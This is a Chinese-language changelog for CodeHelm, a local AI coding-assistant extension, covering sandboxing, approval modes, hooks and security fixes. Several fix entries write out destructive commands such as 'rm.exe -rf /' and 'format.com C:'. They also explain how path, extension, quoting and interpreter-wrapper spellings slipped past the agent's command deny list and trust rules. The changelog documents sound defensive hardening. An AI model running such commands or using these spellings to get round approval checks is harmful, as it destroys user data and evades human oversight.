# Changelog

本项目版本变化遵循 [Keep a Changelog](https://keepachangelog.com/zh-CN/1.1.0/)，
版本号遵循 [Semantic Versioning](https://semver.org/lang/zh-CN/)。

## [Unreleased]

### 新增

- **统一 CLI 与 Headless Harness（Spec 009）**（`src/cli/`、`src/daemon/webRunner.ts`、`scripts/smokeCli.js`）：
  - 新增独立 CLI 入口 `src/cli/index.ts` → `out/cli/codehelm.js`（排除出 VSIX，零扩展体积增量）并声明 `bin: { "codehelm": "out/cli/codehelm.js" }`；
  - `codehelm web [--workspace .] [--open]`：一键启动本地三栏 Web Harness 工作台；
  - `codehelm run "<prompt>" [--plan|--dev] [--verify] [--json]`：终端无头流式执行 `realAgent`（同核复用沙箱、`.codehelm/harness.json`、`protectedPaths`、`hooks.json` 与 `verify_checks`，默认审慎模式 fail-closed 拦截写盘与未授权命令，`--plan` 纯只读规划，`--dev` 自动应用非受保护路径补丁，`--verify` 后置工程校验，`--json`/`--ndjson` 适配脚本与 CI）；
  - `codehelm doctor [--workspace .] [--json] [--offline]`：一键五维体检模型配置与在线连通性（全程密钥脱敏）、沙箱后端、Git Worktree、`harness.json` 与 `hooks.json` 合法性；新增 `npm run smoke:cli` 并纳入 CI 门禁。

### 重构与质量加固

- **核心大模块零行为变更拆分与真浏览器 CDP 视觉冒烟**：将 `realAgent.ts`、`webBridge.ts`、`workbenchPanels.js` 拆分为职责单一的子模块（`toolSchemas.ts`/`toolDispatcher.ts`、`webSessionCoordinator.ts`/`webWorkspaceOps.ts`、`workbenchFileTree.js`/`workbenchOpsPanel.js`），并新增 `scripts/smokeBrowser.js`（`npm run smoke:browser`）验证三栏几何边界、IDE 文件树、命令面板与深浅主题。

## [1.4.0] - 2026-12-09

### 新增

- **并发多会话工作台与前后台流严格隔离（Spec 008）**（`src/daemon/webBridge.ts`、`src/webview/workbenchPanels.js`、`web/`）：
  - 新增 `web.sessions.list` / `create` / `switch` / `close` 并发协调器：并行新建会话不中断后台任务，后台会话事件不串流污染前台对话，切回活跃会话经 `session.resume` 无损恢复挂起审批/补丁卡且不重复落库；
  - 独立 Web 工作台左栏新增「活跃会话」管理区（`+ 并行` 按钮、8 态状态圆点、`WT` 隔离徽标、待审批/补丁数字徽标与悬停关闭），`Ctrl+K` 命令面板同步支持「新建并行会话」。
- **声明式工作区插件钩子与热重载闭环（Spec 008）**（`src/daemon/declarativeHooks.ts`、`src/daemon/serviceRegistry.ts`、`src/daemon/server.ts`）：
  - 支持 `<workspace>/.codehelm/hooks.json`（≤16 条，`beforeTool` / `afterTool` / `onSessionEnd` + `toolMatch` 通配 + `timeoutMs` 钳制），加载与执行前双重 fail-closed 拦截非安全命令，经沙箱执行并剥离凭据环境变量；
  - `ServiceRegistry` 新增 `replaceHooksByGroup` 按分组原子替换钩子，daemon 新增 `hooks.reload` RPC 并在 `addWorkspaceRoot` 切换工作区时自动重载目标目录钩子；Web 工作台「终端 & 服务」面板支持展示声明式钩子状态、告警与一键「重载钩子」。

## [1.3.0] - 2026-12-06

### 新增

- **多块原子补丁、命令流式输出、真实 Token 统计与 `/` 斜杠命令（Spec 003）**（`src/daemon/multiPatch.ts`、`src/daemon/tools.ts`、`src/daemon/model.ts`、`src/webview/slashCommands.js`）：
  - `apply_patch` 支持单文件 `edits: [{ search, replace, replaceAll? }]` 多块原子替换（兼容旧单块参数），自动保持 CRLF/LF，失配输出最接近行号与上下文片段，任一块失败整体不产补丁；
  - `bash_execute` 按 120ms 节流推送脱敏后的 `tool.output.delta` 实时流式输出（尾部保留 4000 字符），联动 `AbortSignal` 终止进程树；
  - 默认启用 OpenAI `stream_options.include_usage`（遇不兼容 400/422 端点自动降级重试）与 Anthropic 用量解析，精确统计真实 Token 与提示词缓存命中（`estimated: false` / `cached`）；
  - 新增 `/plan` `/dev` `/compact` `/clear` `/rollback` `/rules` `/export` 斜杠命令（支持 `/plan <任务>` / `/dev <任务>` 单轮覆盖）及历史会话实时搜索与 Markdown 导出。
- **独立三栏本地 Web Harness 工作台与配置闭环（Spec 004 / Spec 005）**（`src/webview/transport.js`、`src/daemon/webGateway.ts`、`src/daemon/webBridge.ts`、`src/daemon/userConfig.ts`、`out/web/`）：
  - 抽离统一 `PanelTransport` 适配层，一套前端同时运行于 VS Code `postMessage` 与浏览器同源 `WebSocket`；独立工作台产物分包至 `out/web/`（排除出 VSIX，插件体积零增长）；
  - 提供仅绑定 `127.0.0.1` 的本地安全网关（防 DNS Rebinding Host 校验、一次性 `ticket` 换 `HttpOnly; SameSite=Strict` Cookie、WS Host+Origin+Cookie 三重门禁、严格 CSP）及左（动态工作区切换与会话检索）/中（对话与输入）/右（懒加载文件树与预览、Git 内联 Diff、实时用量看板）三栏工程界面；
  - 模型与主题配置持久化至 `~/.codehelm/config.json`（POSIX `0600` / Windows DACL 加固），支持扩展版 `model.update` 免重启热切换。
- **Harness 工程运行时：任务清单、只读子代理与校验闭环（Spec 006）**（`src/daemon/todoState.ts`、`src/daemon/subagent.ts`、`src/daemon/harnessVerify.ts`、`src/daemon/harnessConfig.ts`）：
  - 新增 `todo_write` 与 `todo.updated` 事件维护四态任务清单（≤30 项、单条 ≤200 字符），上下文压缩后自动保留未完成项；
  - 新增 `spawn_subagent` 与 `subagent.started`/`subagent.ended` 事件，提供 depth=1 只读隔离调研子代理（硬限定 5 个只读工具，白名单外 fail-closed 拒绝）；
  - 新增 `verify_checks` 优先读 `.codehelm/harness.json` 配置、否则自动探测 `package.json`/`Cargo.toml`/`go.mod`/`pyproject.toml`，逐条经命令策略与审批门控执行并输出紧凑 PASS/FAIL 摘要（失败保留末尾 35 行）；
  - 支持 `.codehelm/harness.json` 配置 `verify`/`protectedPaths`/`contextFiles`/`maxToolRounds`/`maxSessionTokens`/`compactionMode`，损坏或越界安全降级并告警。
- **服务化扩展槽、命令面板、终端与服务面板及轨迹导出（Spec 007）**（`src/daemon/serviceRegistry.ts`、`src/webview/commandPalette.js`、`web/`）：
  - 新增 `ServiceRegistry` 运行时服务容器及 `ToolSlot` / `ContextSlot` / `LifecycleHookSlot` 三类异常隔离扩展槽；
  - 工作台新增 `Ctrl+K`/`Cmd+K` 全局命令面板与「终端 & 服务」面板，新增 `web.services.status` / `web.verify.run`（双重安全门控）/ `web.trace.export`（JSON/Markdown 轨迹导出）。
- **独立入口瘦身、`services.list` 实时闭环、双端对齐与 CI `smoke:web` 门禁**（`src/daemon/webMain.ts`、`shared/protocol.ts`、`scripts/smokeWeb.js`、`.github/workflows/ci.yml`）：
  - 剥离独立 Web 入口为 `node out/web/server.js`（`npm run web` / `web:open` 同步更新，旧 `--web` 参数提示迁移），显著收紧 daemon 打包体积；
  - 新增 `services.list` RPC 暴露实时 `ServiceRegistry` 快照，`web.services.status` 对接实时注册表并兼容外部 daemon 降级；
  - VS Code 侧边栏与 Web 工作台双端对齐 Commit Graph 迹线与 Todo/Subagent 展示；新增 `npm run smoke:web` 端到端冒烟并纳入 CI `test` 门禁。

### 安全

- **解释器/包装器免审批白名单降级为精确匹配**（`src/daemon/trust.ts`、`SECURITY.md`）：将 `sh`/`bash`/`zsh`/`cmd`/`powershell`/`pwsh`/`node`/`python`/`env`/`xargs`/`sudo` 等 34 个解释器与包装器纳入 `INTERPRETER_PROGRAMS`，命中后强制只生成整条 `exact` 规则，封堵内联代码免审批放大风险。

## [1.2.0] - 2026-12-01

### 新增

- **Git Worktree 任务隔离与安全合并**（`src/daemon/worktreeManager.ts`、`worktree.*` RPC、面板「隔离」开关）。
  支持在独立工作树（`.codehelm/worktrees/<sessionId>/`）与临时分支 `codehelm/wt-*` 中执行高风险跨文件修改与命令验证，
  会话期间全部读写、代码库索引与命令行沙箱严格锁定于工作树且屏蔽主工作区未保存脏缓冲；任务完成后可通过 `worktree.diff`
  查看有界差异并通过 `worktree.merge`（`squash` 压缩合入 / `merge` 合并提交）合回主工作区，合并前强制校验编辑器脏文档与
  主工作区清洁状态，遇冲突立即原子回退并完整保留隔离改动且提供冲突文件快捷打开入口；支持面板自动扫描并一键恢复/清理
  重启遗留的 `orphaned` 孤儿工作树；新增配置项 `codehelm.agent.worktreeDefault`。
- **打包体积优化**：通过排除开发示例目录 `examples/**`、压缩产物 `out/media/webview.html` 以及归档 v1.0 之前的历史日志至
  `docs/changelog-pre-1.0.md`，显著释放 VSIX 包体空间。
- **轻量代码库索引与符号地图（Repo Map）**（`src/daemon/repoMap.ts`、`repo_map` 工具）。真实 Agent 启动会话时
  自动扫描工作区源码并提取多语言顶层符号（TS/JS/Python/Go/Rust/Java/C/C++/C#/Markdown），按规范路径护栏跳过
  忽略目录与越界符号链接，以内存增量缓存（`mtimeMs` + `size`）加速二次命中；超预算时按当前提示词与附件相关性优先
  筛选并受 4,000 字符上限约束；同时向常规与计划模式开放只读工具 `repo_map` 按需查看任意子目录结构。可通过
  `codehelm.agent.repoMapEnabled` 开关控制。
- **长会话上下文结构化自动压缩**（`src/daemon/contextCompaction.ts`）。升级原有纯丢弃式滑动窗口裁剪：将移出
  窗口的较旧工具轮次提炼为结构化工作记忆（已检查文件、文件改动与补丁结果、命令执行结果与关键进展），经 `redactSecrets`
  脱敏后幂等合入系统消息受限摘要块（≤ 2,400 字符），并跨计划→执行阶段保留。内置零延迟确定性压缩作为保底与 HTTP 413
  紧急降级通路，在默认 `auto` 模式下于上下文高水位（80%）尝试带 10s 超时回退的模型语义压缩，可通过
  `codehelm.agent.compactionMode`（`auto` / `deterministic` / `off`）切换。

- **工作区项目规范自动加载（`AGENTS.md` / `.codehelm/rules.md`）**（`src/daemon/projectRules.ts`）。真实 Agent
  在每轮会话启动时自动读取主工作区根目录的 `AGENTS.md` 与 `.codehelm/rules.md`（若存在），经工作区路径越界校验与
  6,000 字符上限截断后注入系统提示词，并在执行迹线中留痕；项目代码规范、构建命令与团队约定无需在每次对话中重复说明。
- **极简协作档位：审慎模式 / 开发模式**（`#btn-dev-mode`、`isDevModeAutoApprovable`）。输入框工具栏新增「开发」
  模式开关：默认保持审慎模式（按原风险分级审批）；开启「开发」模式后，对**严格非复合**（无 `&&` / `||` / `;` /
  `|` / 重定向 / 命令替换）的只读查询与常见本机测试、Lint、类型检查命令（如 `npm test`、`vitest`、`jest`、`pytest`、
  `go test`、`cargo test`、`tsc --noEmit`、`eslint` 等）自动放行并在执行迹线审计记录；任何高危命令、策略黑名单命令
  与文件落盘改动仍严格走审批卡或原生 Diff 审查。
- **多文件改动清单（Review Queue）与一键批量应用**（`src/webview/cards.js`）。单场会话涉及 ≥ 2 个文件补丁时，
  在待办条上方自动浮现可折叠的变更清单，汇总文件数、待审数量与 `+N / -M` 行增删统计；每行支持一键打开原生 Diff
  或单独应用，待审 ≥ 2 项时提供**「全部应用 (N)」**与**「全部拒绝」**批量操作（并与现有会话级快照回滚无缝衔接）。
- **底部模型 chip 快捷切换浮层（热切换，免重启 daemon）**（`model.update` RPC、`src/webview/statusBar.js`）。
  真实模式下点击底部状态行的当前模型 chip 即弹出快捷模型切换浮层，按当前服务商列出可用模型，点选即同步持久化配置并通过
  `model.update` 热切换当前连接模型（不重启 daemon、不打断会话），浮层底部仍保留直达「完整模型设置…」入口。
- **终端选区右键一键排查**（`codehelm.sendTerminalSelection`、`src/quickFix.ts`）。在 VS Code 集成终端中框选报错
  栈或命令输出后，右键选择「将终端选中输出发送给 CodeHelm 排查」，即可将选中输出（超长保留尾部核心报错栈）直接带入
  CodeHelm 面板分析根因并给出修复方案。

### 修复

- **命令硬拒绝不再被程序名写法绕开**（`tools.ts#normalizeCommandPrograms`）。`DEFAULT_DENY_PATTERNS` 与
  `HIGH_RISK_PATTERNS` 都是对命令文本跑正则、且要求程序名后紧跟空白，于是 `rm.exe -rf /`、`DEL.CMD /s`、
  `format.com C:`、`rm "-rf" /` 全部不命中 —— 内置硬拒绝整层失效，只剩"需要人工审批"。现在比对前先把每个
  片段的程序名规范化（取路径末段、剥可执行扩展名、去引号、跳过 `sudo` / `env FOO=1` 这类启动器前缀），
  原文与规范化文本双份比对；风险分级同步收紧，`rm.exe -r dist` 仍判 high。规范化只用于匹配，
  `allowPrefixes` 仍按原始文本比对，白名单范围不会因此放大。

## [1.0.0] - 2026-11-28

### 重大变更（品牌更名）

- **项目正式更名为 `CodeHelm`**：脱离单一模型厂商绑定（原 `dsh` 为 DeepSeek Harness 简称），定位为
  轻量可控、多模型通用的本地 AI 编程助手。扩展包名改为 `codehelm`，命令与配置前缀统一为 `codehelm.*`，
  工作区会话与轨迹目录改为 `.codehelm/`，原生补丁 Diff URI scheme 改为 `codehelm-patch`，环境变量统一为
  `CODEHELM_*`，并换装全新舵轮（Helm）品牌图标。

### 新增

- **模型服务商预设与 Ollama 本机自动发现**（`src/modelPresets.ts`）。设置面板顶部新增服务商预设按钮
  （DeepSeek / Ollama 本地 / 硅基流动 / 阿里云百炼 / OpenRouter / Claude / 自定义），点击一键填入
  对应端点与协议并立即探测可用模型；支持解析 Ollama 原生 `/api/tags`，且指向本机回环地址
  （`localhost` / `127.0.0.1` / `[::1]`）的端点允许在无 API Key 时直接进入真实模型模式，不再误落
  演示模式；模型下拉右侧补充「刷新模型列表」按钮，底层高级参数（Base URL / Provider / 轮次上限 /
  采样温度 / Agent 预设）收进折叠区，大幅降低首次配置门槛。
- **输入框 `@` 上下文引用**（`src/mentionSupport.ts`）。在输入框输入 `@` 或点击工具栏 `@` 图标即可
  弹出补全菜单，支持精准引用工作区任意文件（优先展示已打开文档并读实时缓冲区）、`@problems`（当前
  工作区全部错误与警告）及 `@git`（当前未提交的 `git diff`），选中后以可移除 chip 暂存并随消息发送。
- **编辑器报错行 Quick Fix 入口**（`src/quickFix.ts` / `src/quickFixProvider.ts`）。在任意错误或警告
  诊断行按 `Ctrl+.`（点击灯泡）即可选择「用 dsh 修复此问题」，自动携带诊断详情与上下文代码发起修复。
- **前端面板 UI 与文案打磨，以及 Marketplace / Open VSX 发布流程准备**。统一工具栏 SVG 图标、优化
  空态引导与设置面板层级、底部当前模型 chip 支持一键点开模型设置；`package.json` 完善商店分类/关键词
  及 `publish:marketplace` / `publish:openvsx` 脚本，`.github/workflows/release.yml` 补充基于
  `VSCE_PAT` / `OVSX_PAT` 的可选自动发布步骤。
- **真·多根工作区：读写放开到全部文件夹**。此前多根窗口里 dsh 只认第一个文件夹，其余文件夹里的
  读写一律报「路径越界」—— 面板虽有一条提示解释原因，但用户在第二个文件夹下工作时等于没有这个
  扩展。现在扩展把 `workspaceFolders` **全部**作为 `--workspace` 传给 daemon（`buildDaemonArgs()`，
  daemon 侧按出现顺序收集、`[0]` 即主根），读写边界随之放开；`initialize` 另附可选
  `workspaceRoots` 供 daemon 核对（真正裁决点仍是启动参数，两者不一致只告警、不拒连 —— 旧客户端
  可能传同一路径的另一种写法，硬拒会把正常连接打断）。
  **有意保留主根的三处**：`.dsh/`（轨迹、日志、快照、信任、记忆、端口文件）、相对路径锚点、
  命令初始 cwd。理由是一次会话只有一份记录 —— 按根拆开就要在回滚时跨目录合并，会话列表也会出现
  重复项。**有意不做**：每根一个 daemon（端口文件 / 单 token / 单 trust store 都以「一个进程」为
  前提）；动态增删根热更新（`start()` 只解析一次，改文件夹后需重载窗口，与"改 `daemon.command`
  要重启"同级）。
  面板首条提示的措辞随之改为「可读写全部 N 个 / 记录只在主根 / 换目录请自己写 `cd`」——
  原来那句"请单独打开那个文件夹"已作废。新增 3 例单测（参数拼接 2 例、文案 1 例）。
- **会话结束给出本场用量与过程质量汇总**（成本面板）。此前 token 只出现在两处：轨迹里每条
  「model 调用（约 N token）」的明细，以及撞到预算上限时的一句告警 —— 说得清"哪一次花了多少"，
  说不清"这一场一共花了多少、跑得顺不顺"。现在会话结束时状态行出现一枚 `≈12.3k tok` 的 chip，
  点开是迹线抽屉顶部的汇总：用量（token / 调用次数）、工具调用数与失败数及平均耗时、
  审批请求与拒绝数、失败分类分布。
  三个刻意的取舍：**只在结束时出现**（会话进行中那个数一直在涨，常驻显示就是跳动噪音）；
  **没有模型调用就整块隐藏**（mock 会话显示 `0 tok` 会被读成"没花钱"，实际是"没测到"）；
  **估算写在脸上**（`≈` 前缀 + 一行说明 —— 本地用量是按字符数推算的，不标就会有人拿去和账单对账）。
  数据源是已有迹线的结构化字段（`tokens` / `ok` / `durationMs` / `errorKind`），**没有新增协议、
  也没有新增采集点**；聚合是扩展侧的纯函数 `summarizeTrajectory()`，可单测。
  刻意**不做**「轮次耗尽次数」：它只存在于中文明文里（`工具调用已达上限（N 轮）`），
  靠文案匹配统计，文案一改就静默归零 —— 那比不显示更糟。
  边界：断线重连后、或切回历史会话时看不到该场成本（那些场景下 webview 没有收到迹线事件流），
  要复盘历史会话只能读 `.dsh/trajectory/<sessionId>.jsonl`。
- **长期记忆可在设置面板里逐条改写**（`memory.update`）。此前只有「删除」—— 一句记错了字，
  想改只能删掉再让模型重新记一遍；而重新记要再走一次审批，且**创建时间会变成此刻**
  （提示词按「从旧到新」排列，一次错别字修正就把一条三周前的约定挪到末尾，模型据此误判哪条更近）。
  现在点条目上的「编辑」即行内改写：只换正文，`id` 与 `createdAt` 都不动；清洗规则与新增完全一致
  （单行化、截到 200 字）。三种拒绝都**明说**而不是静默：内容为空（那是删除的语义）、
  与另一条已有记忆重复（不静默合并）、id 已不存在（多半是另一个窗口刚删掉，回 `-32013` 让前端刷新列表）。
  失败会弹提示 —— 与删除不同，改写失败若静默刷新，界面看起来就是「改回了旧文本」，
  用户很容易以为是自己没改上。协议：新增 `memory.update`，前端消息 `memory.update`。

### 变更

- **打包体积治理：VSIX 337.5 KB → 262.2 KB（−75.3 KB，−22%）**。门槛连着几轮贴着上限走
  （余量只剩 2.5 KB），而包里最大的三份全是未压缩的构建产物：`webview.js` 374 KB、
  `daemon/index.js` 209 KB、`extension.js` 133 KB。三件事：
  ① 三份 bundle 开 esbuild `minify` —— 包本身不带 sourcemap（`.vscodeignore` 里 `**/*.map`），
  所以「保留可读产物便于调试」在这里换不到任何东西：装到用户机器上的那几份从来没人读；
  ② 开 `charset: 'utf8'` —— 默认会把非 ASCII 转义成 `\uXXXX`（每字 6 字节），而本项目的中文文案
  在 daemon bundle 里就有 5000 多处，这一项单独省 25.6 KB 原始字节；
  ③ `webview.css` 随构建压缩（它被**内联**进 HTML，压缩收益直接算进面板），`ws/README.md`
  剔出包（运行期只 require 它的 `lib/`）。
  实测各步收益（原始字节，不含 sourcemap）：只加 utf8 716→691 KB；再加 minify → 353 KB；
  CSS 44.5→27.1 KB。压缩前后逐一比对：36 个 CSS 自定义属性、80 处 `var()` 引用无缺失
  （未解析到的全是宿主提供的 `--vscode-*`），产物末尾仍导出 `activate` / `deactivate`
  （minify 不动属性名）。
  **体积门槛随之从 340 KB 降到 280 KB**：对当前 262.2 KB 留约 18 KB 余量（够 9 个同规模功能，
  #72 +1.8、#73 +1.9 KB）。留着 340 KB 等于给未来 78 KB 的膨胀留白，而这条守卫的全部价值就是
  「一膨胀就红」。清单 34 → 33 个文件。
- **接入 ESLint 与 Prettier，并一次性全仓重排（101 个文件）**。此前只有 tsc 与 `.editorconfig`：
  `.editorconfig` 管得住「新文件怎么缩进」，管不住「已有代码长什么样」—— 不同批次写下的代码
  在折行、引号、尾随逗号上各有主张，同一个文件里能看到两种风格。
  现在分工明确：**Prettier 独占排版**（`printWidth: 100`、单引号、`endOfLine: auto` 以兼容本机
  CRLF 工作树），**ESLint 只管 tsc 看不见的语义**，格式类规则由 `eslint-config-prettier` 整体
  关掉 —— 否则两个工具会为了「逗号该不该换行」互相改。`npm run check` 与 CI 都已接入
  `lint` / `format:check`。
  Markdown 刻意排除在 Prettier 之外：表格列宽与列表续行是人工排版意图，格式化成另一套只会
  在 CHANGELOG 这类按版本手工分段的文档里制造大量无语义 diff。
- **ESLint 首轮清掉 13 处真实问题**（不是靠关规则过关，也没有新增任何 `// eslint-disable` 之外的
  变通）：`realAgent.ts` 主循环里 `reasoning` 赋值后从未被读（死代码，已删）；`webviewPanel.ts`
  与 `realAgent.test.ts` 各有一个导入后没用到的符号；`sandbox.ts` / `sessionHistory.ts` /
  `runIntegrationTests.js` 三处「先给初值、紧接着无条件覆盖」的赋值（`no-useless-assignment`）；
  `trajectoryStore.ts` 脱敏正则里多余的转义 `\-`（字符类末尾的连字符不需要转义）。
  另有 5 处属于**有意为之**的写法，保留原逻辑并写明理由后定向豁免：`panelCore.js` 里
  `$('id', HTMLTextAreaElement)` 的第二个参数是类型令牌（只服务 JSDoc 的 `@param {new () => T}`）、
  `daemonManager.ts` 读 `/proc/<pid>/cmdline` 时就是要匹配 NUL 分隔符、`model.test.ts` 里
  「永不出增量」的静默流生成器、以及 `sandbox.ts` / `tools.ts` 两处刻意延迟的 `require('child_process')`。
- **CI 的 test job 增加 Lint 与 Format check 两步**（在类型检查之前），PR 里出现未格式化或
  ESLint 不过的代码会直接在两个平台上红。
- **`.vscodeignore` 补上 lint / 排版配置**：新增配置文件后 VSIX 清单从 36 个变成 38 个、体积
  涨 5 KB —— 是 `checkPackage` 的清单守卫当场报出来的（否则就是又一次「体积虚涨，没人发现」）。
  `eslint.config.*` / `.prettierrc*` / `.prettierignore` 只是开发期配置，运行时用不上，已排除。
- **CI 的 OSV-Scanner 改为自己串三步，并降为非阻断（信息性）**。此前调官方可复用工作流，它在
  v2.6.0 上**必然失败**，且原因不在我们这边：该工作流自己用 `--output=results.json` 写结果，
  而 v2.6.0 的 scanner 已把 `--output` 废弃成「只警告、不落盘」→ 结果文件不存在 → 它自带的
  「扫描是否产出结果」守卫判失败 → job 恒红。可复用工作流 job 又不接受 `continue-on-error`
  （只认 name/uses/with/secrets/permissions/needs/if/concurrency/strategy，多写一个键直接语法错误），
  连降级都做不到。现在改为自己串「扫描 → 上传 SARIF」，用未废弃的 `--output-file` 直接产 SARIF，
  并加 `continue-on-error: true`：阻断门禁仍由 `npm audit`（只查生产依赖、只拦高危）承担，
  而 OSV 扫的是整个 lockfile（含 devDependencies），噪音足以把日常 PR 按住 —— 它每次都跑、
  结论照常进 Security → Code Scanning，只是不卡合并。
- **多根工作区：面板显式说明「只作用于第一个文件夹」**。此前只有输出通道里一行 `logger.info`，
  面板上一片安静 —— 用户在第二个文件夹的文件上读写被拒时看到的是「路径越界」，很容易读成
  "越权 / 权限没配好"，排查方向完全错。现在首个 surface 就绪时推一条 notice：说清实际根是哪一个、
  另外几个文件夹是哪几个、以及那些文件夹里的读写会报路径越界。提示带一次性闸门 —— 侧边栏、
  编辑器面板、窗口重载都会走 `ready`，不加闸门会连推好几条。
  **没有**做真·多根（root 变数组后，`.dsh/` 锚定哪个根、快照/轨迹/回滚路径怎么跟，全要改），
  也没有加 `dsh.workspace.root` 配置项：前者动的是安全边界，留到线 C 再议。
- **目录遍历改为异步：grep / glob 不再占住 daemon 事件循环**。`walkFiles` 原先是同步递归
  （`fs.realpathSync` + `fs.readdirSync`），整趟遍历期间一次都不让出事件循环。实测（2KB × 4000
  文件）它会把 3 秒预算占满，期间 5ms 定时器**一次都没被调度**（`ticks=0`）；而 daemon 的心跳 ping、
  流式增量、工具结果回传全在同一个循环里 —— 用户感知是"打字一顿一顿"，极端情况下心跳连续 3 次
  超时还会触发重连。现在 `walkFiles` 是 `async function*`、`grepFiles` / `globFiles` 改 `for await`、
  单文件读取走 `fs.promises` 并**分批并发**（8 个在飞；libuv 线程池默认 4 线程，够填满磁盘读）。
  改后同一份数据实测：事件循环最大停顿 **2997ms → 15ms**；500 个文件的总耗时 **313ms → 70ms**；
  2 万个文件在同一个 3 秒预算内扫描量翻倍。输出顺序仍是**遍历序**而非完成序 —— 并发只作用在"读"，
  匹配与追加严格按批次内原顺序执行，遍历能跑完时结果与改造前逐字节相同（基准脚本对摘要做了比对）。
  预算（深度 24 / 条目 3 万 / 墙钟 3 秒）一条没减：异步只解决"不阻塞事件循环"，不解决"搜索可能跑很久"。
  `readFileRange` 保持同步（单文件、16MB 上限，不构成累积阻塞），签名与调用点都未变。

### 修复

- **`file.read` / `readTextFile` 会把整个文件读进内存（大文件可把 daemon 打到 OOM）**。两处都是
  `fs.readFileSync` 拿全份文本、截断后只回一小段，于是工作区里放一个几百 MB 的日志 / SQL 备份 /
  模型权重时，一次读取就先把整份内容摊进 V8 堆。实测 256MB 文件：整份读 `heapUsed` 260.8MB、
  `rss` 294.8MB；同一个文件按前缀读是 4.8MB / 38.9MB。daemon 是**单进程多窗口复用**，
  这种读取一次就能把所有会话一起拖垮。
  现在统一走新增的 `readTextCapped()`：先 `statSync` 拿大小，再 `openSync` + `readSync` 只读
  `min(size, maxBytes)` 个字节，内存占用与文件大小解耦。三处细节：① `truncated` 按**文件大小**判定
  —— 截断后的字符数永远不超过上限，拿它比会恒为假，于是"读了一半"被当成"读完了"；② 末尾切在多字节
  字符中间时用 `StringDecoder` 丢掉那半个字符，输出里不会出现 U+FFFD；③ 读是循环的，`readSync`
  允许短读（信号中断、网络盘）。`file.read` 的 `maxBytes` 另加硬上限（16MB，与范围读取同一档）：
  以前调用方传多大就读多大。
  补丁链路一并收口：`tryReadFile` 只读前缀，`checkPatchConflict` 对**超过 16MB 的文件一律判冲突** ——
  不拿"前 N 字节与快照相同"去覆盖整个文件（那会丢掉文件余下部分）。新增 6 例单测；
  两处反向验证：退回整份读取 → 2 例变红（多字节切半、目录当普通文件），去掉大文件冲突判定 →
  该例变红（回传的是 16MB 前缀而不是 `undefined`）。
- **引号包裹的凭据值只脱掉第一个词**。通用「键=值」规则的取值部分是 `[^\s'"]+` —— 遇空白即收尾，
  于是 `password="my pass word 123"` 落盘成 `password="[REDACTED] pass word 123"`，后半截明文照样进了
  `.dsh/trajectory/*.jsonl`。`secret: 'super secret key'`、`api_key="a b c"`、`token='x y z'` 同理。
  现在取值的三种形状按序试：**双引号包裹**（吃到闭合引号）、**单引号包裹**、**裸值**（吃到空白）。
  四处细节都是有理由的：① 闭合引号写成 `"?` 而不是 `"` —— 工具输出撞到长度上限时是
  `password="abc def` 这种半截形态，要求闭合就一个字符都匹配不上，整段明文留下（报告里建议的
  `['"][^'"]*['"]` 正好有这个反向缺口）；② `[^"\n]` 里排除换行，引号没闭合时不会跨行把后续整段
  日志打成 `[REDACTED]`；③ 引号连内容一起换成 `[REDACTED]`，落盘成 `password=[REDACTED]`，
  比"保留引号 + 部分打码"更不容易误读；④ 键名侧补 `['"]?`，否则 JSON 形态 `{"password": "…"}`
  的键名自带引号、`[:=]` 对不上，**整条规则一个字都不脱**（这一项是实测新发现的，报告里没提）。
  新增 7 例单测；反向验证：把三条规则退回旧写法后 6 例变红（第 7 例是「不误伤」守卫，本就该两边都绿）。
- **握手判定补齐「空 token」的 fail-closed 短路**。`verifyHandshake` 此前无条件把 token 拼成
  `Bearer ${token}` 再比摘要：token 为空时期望值退化成 `SHA-256("Bearer ")` —— 一条谁都背得出来的
  字符串，等于"发一条 `Authorization: Bearer ` 即通过"，一次配置异常就把鉴权关掉。
  **先说清可达性**：① 内置 daemon 在 `index.ts` 启动时就 `if (!args.token) exit(1)`，正常启动走不到
  这里；② 实测 Node 的 HTTP 解析器会把头部值的尾随 OWS 吃掉（发 `Authorization: Bearer `、甚至
  `Bearer  `，到达 `req.headers.authorization` 时都是 `"Bearer"`），所以经真实网络也命中不了
  `"Bearer "`。**结论：当前代码路径下不可利用**，缺的是判定函数自己的 fail-closed —— 换一个启动器
  （库调用 / 嵌入 / 测试）就漏，而这正是安全边界不该有的语义。
  现在首行短路：非字符串或空串一律 `return false`，与 `authorization` 无关。顺带钉住一个更隐蔽的
  形态：token 为 `undefined` 时模板串会拼出 `"Bearer undefined"` —— 那是一条**可预测的口令**，
  同样被首行拦下（且不抛错）。改写了 1 例（6 条断言，含非字符串）；反向验证：停用短路后该例
  立刻变红（`expected true to be false`）。
- **高危程序的路径 / 扩展名写法绕过「只允许整条信任」的限制**。信任规则的脱敏模板是「程序 + 首个参数」，
  高危程序（`rm`/`del`/`format`/`kill`/`chmod`…）只允许生成整条 exact；但判定时是拿 `programOf()` 的
  原始首 token 与清单做字符串精确比对，于是同一程序的其它写法全部落在清单外：`/bin/rm -rf dist`、
  `./rm`、`..\bin\del`、`rm.exe`、`DEL.CMD`、`C:\Windows\System32\format.com`、`'rm' -rf /`。
  这些命令会被**错误地**派生成宽松前缀（`prefix:/bin/rm -rf`）—— 用户批准「删 `dist`」就等于批准了
  此后的「删 `/`」。现在 `programOf()` 先规范化再比对：引号开头的命令按成对引号取程序（否则引号本身
  就让 token 解析落空）、取路径最后一段（POSIX 与 Windows 分隔符都当分隔符）、剥掉尾部点与空格
  （Win32 会吃掉 `del.` 的尾点）、剥掉 `.exe/.com/.cmd/.bat`、统一小写。四步都只会让判定更严，
  而规则模板仍由原始 token 拼出，因此**既有 prefix 规则与已落盘的 `trust.json` 都不需要迁移**。
  比对的是「路径最后一段 + 剥扩展名后的全名」，不做子串匹配：`rmtool`、`format-report.js` 照旧走前缀。
  新增 7 例单测；反向验证（把 `programOf` 退回旧写法）后 6 例变红 —— 剩下的那例是「不误伤」守卫，
  本就该两个方向都绿。**仍未覆盖**：解释器 / 包装器前缀（`cmd /c`、`sh -c`、`env rm`、`xargs rm`）
  解析出的是解释器本身，不在这条判定范围内（见 `SECURITY.md` 残余风险）。
- **轨迹脱敏补齐现代凭据格式**。规则表此前只认 OpenAI `sk-`、GitHub `ghp_` 一族、AWS `AKIA`、
  Slack、`Bearer` 与「键=值」几种形态，于是 Google API Key（`AIza…`）、GitHub fine-grained PAT
  （`github_pat_…`）、GitLab PAT（`glpat-…`）、Anthropic（`sk-ant-…`）、Stripe（`sk_live_…`，
  与 `sk-` 只差一个分隔符，旧规则一条都不命中）以及 PEM 私钥都会被原样写进
  `.dsh/trajectory/*.jsonl` —— 那份文件是明文审计日志，落进去等于泄了。
